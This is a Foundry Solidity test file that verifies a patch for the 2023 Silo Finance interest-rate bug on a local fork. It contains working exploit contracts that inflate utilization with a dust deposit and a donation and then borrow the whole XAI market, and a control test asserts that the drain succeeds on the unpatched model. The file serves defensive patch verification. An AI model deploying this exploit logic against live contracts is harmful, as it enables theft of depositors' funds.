// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Silo Finance interest-rate logic error (April 2023, Immunefi).
//
// The fix (patch/fix.diff) is the one Silo shipped in InterestRateModelV2: utilization
// (`totalBorrowAmount / totalDeposits`) is capped at 100% in EasyMath.calculateUtilization,
// and the compounded rate rcomp is capped at the per-second rate of 10,000% APR times the
// elapsed time (_compoundInterestRateCAP). The patched runtime in
// patch/runtime/0x7e9e7ea94e1ff36e216a703d6d66ece356a5fd44.hex is the patched source
// compiled with the on-chain InterestRateModel's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground runs
// in "Patched" mode.
//
// Offline state: anvil_state.json is a sparse dump. Like the Playground config, setUp()
// activates the WETH market, registers price providers for WETH/XAI and deals the balances
// the original online run read from mainnet. The dump is served at block 17,139,471, so the
// test forks the latest local block instead of 17,139,470 and advances one block (+24 s, the
// original block delta) with vm.roll/vm.warp instead of rollFork.
//
// Run offline: _shared/run_poc.sh 2023-04-silo_finance_exp --match-path test/silo_finance_exp_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface ISiloLike {
    struct UtilizationData {
        uint256 totalDeposits;
        uint256 totalBorrowAmount;
        uint64 interestRateTimestamp;
    }

    function deposit(address _asset, uint256 _amount, bool _collateralOnly)
        external
        returns (uint256 collateralAmount, uint256 collateralShare);
    function borrow(address _asset, uint256 _amount) external returns (uint256 debtAmount, uint256 debtShare);
    function repay(address _asset, uint256 _amount) external returns (uint256 repaidAmount, uint256 burnedShare);
    function accrueInterest(address _asset) external returns (uint256 interest);
    function utilizationData(address _asset) external view returns (UtilizationData memory data);
}

interface IInterestRateModelLike {
    function getCompoundInterestRate(address _silo, address _asset, uint256 _blockTimestamp)
        external
        view
        returns (uint256 rcomp);
}

ISiloLike constant SILO = ISiloLike(0xcB3B879aB11F825885d5aDD8Bf3672596d35197C);
IInterestRateModelLike constant IRM = IInterestRateModelLike(0x7e9e7ea94e1ff36e216a703D6D66eCe356a5fd44);
IERC20Like constant XAI = IERC20Like(0xd7C9F0e536dC865Ae858b0C0453Fe76D13c3bEAc);
IERC20Like constant WETH = IERC20Like(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IERC20Like constant LINK = IERC20Like(0x514910771AF9Ca656af840dff83E8264EcF986CA);

/// OtherAccount from test/silo_finance_exp.sol: deposits LINK as collateral-only and borrows
/// 1 WETH, which pushes WETH utilization to ~1e13 against the attacker's 1e5-wei deposit.
contract SiloHelperAccount {
    address immutable owner;

    constructor() {
        owner = msg.sender;
    }

    function depositLinkAndBorrowWETH() external {
        require(msg.sender == owner);
        uint256 depositAmount = LINK.balanceOf(address(this));
        LINK.approve(address(SILO), depositAmount);
        SILO.deposit(address(LINK), depositAmount, true);
        SILO.borrow(address(WETH), 1 ether);
        WETH.transfer(owner, 1 ether);
    }
}

/// SiloBugFixReview from test/silo_finance_exp.sol (run = block 1, run2 = block 2), without
/// the console logs. The Playground's synthetic SiloDrain runs the same calls (prime/drain).
contract SiloAttacker {
    SiloHelperAccount public immutable otherAccount;

    constructor() {
        otherAccount = new SiloHelperAccount();
    }

    function run() external {
        require(SILO.utilizationData(address(WETH)).totalDeposits == 0);
        SILO.accrueInterest(address(WETH));

        uint256 depositAmount = 1e5;
        uint256 donatedAmount = 1e18;

        WETH.approve(address(SILO), depositAmount);
        SILO.deposit(address(WETH), depositAmount, false);

        WETH.transfer(address(SILO), donatedAmount); // donation: liquidity up, totalDeposits unchanged

        otherAccount.depositLinkAndBorrowWETH();
    }

    function run2() external {
        SILO.accrueInterest(address(WETH));
        SILO.borrow(address(XAI), XAI.balanceOf(address(SILO)));
    }
}

contract SiloFinancePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x7e9e7ea94e1ff36e216a703d6d66ece356a5fd44.hex";

    uint256 constant XAI_MARKET = 450_000 ether;
    uint256 constant BLOCK_DELTA = 24; // seconds between the PoC's two blocks
    // 10,000% APR per second (10**20 / 365 days), the cap InterestRateModelV2 applies to rcomp
    uint256 constant RCOMP_CAP_PER_SECOND = 3170979198376;
    uint256 constant RCOMP_MAX = 65_536e18;

    address constant PRICE_PROVIDERS_REPO = 0x7C2ca9D502f2409BeceAfa68E97a176Ff805029F;
    address constant CHAINLINK_V3_PROVIDER = 0xe37B8c83138caF12E57632D19c06Eb561D47e423;
    bytes32 constant WETH_INTEREST_TIMESTAMP_SLOT =
        0x00137c28eabea4eda5601e544e6551e6761ee561d32c4142c29e0f892835a363;

    bytes4 constant MAXIMUM_LTV_REACHED = bytes4(keccak256("MaximumLTVReached()"));

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545");
        vm.label(address(SILO), "Silo");
        vm.label(address(IRM), "InterestRateModel");

        // Same state fix-ups as the Playground config (scripts/poc-configs/2023-04-silo_finance.mjs):
        // the dump ships the WETH market as Undefined and only has a LINK price provider.
        vm.store(address(SILO), WETH_INTEREST_TIMESTAMP_SLOT, bytes32(uint256(0x00000000000000010000000000000000)));
        vm.store(
            PRICE_PROVIDERS_REPO,
            0x67aa9b7d2b6d14f3837d07b1073399a41e4104b1d98f169f02cc04f44f14f4b0,
            bytes32(uint256(uint160(CHAINLINK_V3_PROVIDER)))
        );
        vm.store(
            PRICE_PROVIDERS_REPO,
            0x5b38f733da722fcfe5d9b337b942c59079946084a7cd6eca8286c93cf683420b,
            bytes32(uint256(uint160(CHAINLINK_V3_PROVIDER)))
        );
        vm.store(CHAINLINK_V3_PROVIDER, 0xde032e96a833a2191f55c5766e34554d9b07734477ea9cb69c40158c1078e793, bytes32(uint256(0x5460)));
        vm.store(
            CHAINLINK_V3_PROVIDER,
            0xde032e96a833a2191f55c5766e34554d9b07734477ea9cb69c40158c1078e794,
            bytes32(uint256(0xdc530d9457755926550b59e8eccdae76241815570000))
        );
        vm.store(CHAINLINK_V3_PROVIDER, 0x162657b47683a444c2b2fb82376e03caf198e99c178358ea70d353a73d76c411, bytes32(uint256(0x5460)));
        vm.store(
            CHAINLINK_V3_PROVIDER,
            0x162657b47683a444c2b2fb82376e03caf198e99c178358ea70d353a73d76c412,
            bytes32(uint256(0xdc530d9457755926550b59e8eccdae76241815570000))
        );
        deal(address(XAI), address(SILO), XAI_MARKET);
    }

    function _applyPatch() internal {
        vm.etch(address(IRM), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Block 1 of the PoC: seed the attacker exactly like the PoC's setUp(), then run().
    function _primeAndAdvance() internal returns (SiloAttacker attacker) {
        // CREATE2: the dump already has an account at this test's first CREATE address
        attacker = new SiloAttacker{salt: bytes32(uint256(0x5170))}();
        deal(address(WETH), address(attacker), 1e5 + 1e18);
        deal(address(LINK), address(attacker.otherAccount()), 545e18);
        attacker.run();
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + BLOCK_DELTA);
    }

    /// Control: on the original model the dust deposit is re-valued and the XAI market is drained.
    function test_vulnerable_drainsXaiMarket() public {
        SiloAttacker attacker = _primeAndAdvance();
        ISiloLike.UtilizationData memory d = SILO.utilizationData(address(WETH));
        uint256 rcomp = IRM.getCompoundInterestRate(address(SILO), address(WETH), block.timestamp);
        emit log_named_uint("WETH totalDeposits", d.totalDeposits);
        emit log_named_uint("WETH totalBorrowAmount", d.totalBorrowAmount);
        emit log_named_uint("vulnerable: WETH rcomp over 24s", rcomp);
        assertEq(rcomp, RCOMP_MAX, "original model saturates rcomp");

        attacker.run2();
        emit log_named_decimal_uint("vulnerable: attacker XAI", XAI.balanceOf(address(attacker)), 18);
        assertEq(XAI.balanceOf(address(attacker)), XAI_MARKET, "whole XAI market drained");
        assertEq(XAI.balanceOf(address(SILO)), 0);
    }

    /// The same attack against the patched model: rcomp stays tiny, the borrow fails the LTV check.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        SiloAttacker attacker = _primeAndAdvance();
        uint256 rcomp = IRM.getCompoundInterestRate(address(SILO), address(WETH), block.timestamp);
        emit log_named_uint("patched: WETH rcomp over 24s", rcomp);
        assertLe(rcomp, RCOMP_CAP_PER_SECOND * BLOCK_DELTA, "rcomp capped at 10,000% APR over T");

        vm.expectRevert(MAXIMUM_LTV_REACHED);
        attacker.run2();

        assertEq(XAI.balanceOf(address(attacker)), 0, "nothing borrowed");
        assertEq(XAI.balanceOf(address(SILO)), XAI_MARKET, "XAI market intact");

        // The accrual run2() would have done, on its own: interest on the 1 WETH debt is tiny.
        uint256 interest = SILO.accrueInterest(address(WETH));
        emit log_named_uint("patched: WETH interest accrued over 24s (wei)", interest);
        assertLe(interest, RCOMP_CAP_PER_SECOND * BLOCK_DELTA);
    }

    /// An honest WETH market at normal utilization accrues exactly the same interest on the
    /// patched model as on the original one, and the borrower can repay.
    function test_patched_normalUtilizationAccruesSameInterest() public {
        uint256 interestOriginal = _honestMarketInterest(false);
        uint256 interestPatched = _honestMarketInterest(true);
        emit log_named_uint("original: interest on 5 WETH debt over 1 day (wei)", interestOriginal);
        emit log_named_uint("patched:  interest on 5 WETH debt over 1 day (wei)", interestPatched);
        assertGt(interestPatched, 0, "interest still accrues");
        assertEq(interestPatched, interestOriginal, "below 100% utilization the model is unchanged");
    }

    function _honestMarketInterest(bool patched) internal returns (uint256 interest) {
        uint256 snap = vm.snapshotState();
        if (patched) _applyPatch();

        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(address(WETH), alice, 10 ether);
        deal(address(LINK), bob, 10_000 ether);

        vm.startPrank(alice);
        WETH.approve(address(SILO), 10 ether);
        SILO.deposit(address(WETH), 10 ether, false);
        vm.stopPrank();

        vm.startPrank(bob);
        LINK.approve(address(SILO), 10_000 ether);
        SILO.deposit(address(LINK), 10_000 ether, true);
        SILO.borrow(address(WETH), 5 ether); // 50% utilization
        vm.stopPrank();

        vm.roll(block.number + 7200);
        vm.warp(block.timestamp + 1 days);
        interest = SILO.accrueInterest(address(WETH));

        ISiloLike.UtilizationData memory d = SILO.utilizationData(address(WETH));
        assertEq(d.totalBorrowAmount, 5 ether + interest, "debt grows by the accrued interest");

        // the borrower can still repay part of the debt
        vm.startPrank(bob);
        WETH.approve(address(SILO), 1 ether);
        (uint256 repaid,) = SILO.repay(address(WETH), 1 ether);
        vm.stopPrank();
        assertEq(repaid, 1 ether);

        vm.revertToState(snap);
    }
}
